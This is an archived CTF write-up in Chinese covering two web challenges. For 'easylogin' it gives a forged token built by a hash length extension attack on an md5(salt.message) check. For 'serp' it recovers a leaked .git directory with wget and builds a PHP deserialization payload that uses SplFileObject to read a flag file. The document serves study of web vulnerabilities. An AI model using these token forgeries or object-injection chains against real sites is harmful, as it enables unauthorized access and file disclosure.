---
title: CCF2025
author: baozongwi
blog_name: baozongwi's blog
blog_url: https://baozongwi.xyz/
source_url: https://baozongwi.xyz/p/ccf2025
published_at: '2025-08-02'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: nop带我玩
license: 版权归原作者所有
content_hash: sha256:d4405a36c3abfe9a9ecd2f9d93bb86239e3fcf0c428ad80a3329a65ab18e6470
---

> **原文标题**：CCF2025
> **作者 / 博客**：baozongwi（[baozongwi's blog](https://baozongwi.xyz/)）
> **原文链接**：<https://baozongwi.xyz/p/ccf2025>
> **发布日期**：2025-08-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## easylogin

拿到源码

```php
<?php
function generateToken($salt, $message){
    if($salt == "" || $message == "") {
        return false;
    }
    return sprintf("%s.%s", base64_encode($message), md5($salt . $message));
}
function validateToken($token, $salt) {
    list($payload, $hash) = explode(".", $token);
    $message = base64_decode($payload);
    if(md5($salt . $message) == $hash) {
        return $message;
    }
    return false;
}
session_start();
@$salt = $_SESSION["salt"];
if($salt == "") {
    $salt = $_SESSION["salt"] = uniqid();
    $defaultToken = generateToken($salt, "guest");
    setcookie("token", $defaultToken);
}

@$token = $_REQUEST["token"];

$greeting = "";
if ($token && $token != "") {
    $message = validateToken($token, $salt);
    if($message !== false) {
        $greeting = "Wellcome: " . $message . PHP_EOL;
        if ($message !== "guest") {
            $greeting .= getenv("FLAG");
        }
    }else{
        $greeting = "Login failure.";
    }
}
?>
```

`uniqid()`生成的`$salt`固定为13位，直接hash长度拓展攻击即可，网上有的脚本

<https://github.com/shellfeel/hash-ext-attack>

![image](./images/01.webp)

![image](./images/02.webp)

```
Z3Vlc3SAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAJAAAAAAAAAAYWRtaW4=.fdda2e231c688be38eeebdbe1031c19a
```

## serp

git泄露，用githacker恢复失败了，用lazygit成功

```bash
wget -r http://124.133.253.44:33147/.git
```

<https://github.com/jesseduffield/lazygit>

把exe放在`git`目录下双击运行即可，查看commit发现应该是要读取`f1a9.php`

![image](./images/03.webp)

```php
//index.php
<?php
include("./posts.php");
$posts=[new Post("test","test")];
$posts=unserialize(strval($_COOKIE["posts"]));

if($_POST["post"]){
    $post=(new Maker("Post",$_POST["post"]))->getInstance();
    $posts[]=$post;
    setcookie("posts",serialize($posts));
}
```

```php
//posts.php
<?php
class Post {
    public $title;
    public $content;
    public function __construct($title, $content) {
        $this->title=$title;
        $this->content=$content;
    }
    public function __toString() {
        return $this->title. "/" . $this->content;
    }
}
class Maker{
    public $model = "Post";
    public $args=["Title","Contents"];
    protected $obj=null;
    public function __construct($model,$args) {
        $this->model=$model;
        $this->args=$args;
    }
    public function getInstance(){
        if($this->obj==null){
            $this->obj=new $this->model(...$this->args);
        }
        return $this->obj;
    }
    public function __toString() {
        return "object(". $this->model."){". strval($this->getInstance()) ."}";
    }
    public function __destruct() {
        $this->obj=null;
    }
}
```

简单反序列化，直接打就可以了，这里的唯一细节是`...$this->args`，会使得你传入的数组变成正常的两个参数，但是我始终做不出来，后面发现我其实是少了一段关键代码

![image](./images/04.webp)

这里会触发`__toString()`，那么就有办法来进行反序列化了

![image](./images/05.webp)

```php
<?php
class Post {
    public $title;
    public $content;
    public function __construct($title, $content) {
        $this->title = $title;
        $this->content = $content;
    }
    public function __toString() {
        return $this->title . "/" . $this->content;
    }
}
class Maker {
    public $model = "Post";
    public $args = ["Title", "Contents"];
    protected $obj = null;
    public function __construct($model, $args){
        $this->model = $model;
        $this->args = $args;
    }
    public function getInstance() {
        if($this->obj == null) {
            $this->obj = new $this->model(...$this->args);
        }
        return $this->obj;
    }
    public function __toString() {
        return "object(". $this->model ."){" . strval($this->getInstance()) . "}";
    }
    public function __destruct() {
        $this->obj = null;
    }
}

$a = new Maker('SplFileObject',['f1a9.php','r']);
$c = new Maker('SplFileObject',['index.php','r']);
$b = [new Post($a,$c)];
echo urlencode(serialize($b));
```

![image](./images/06.webp)
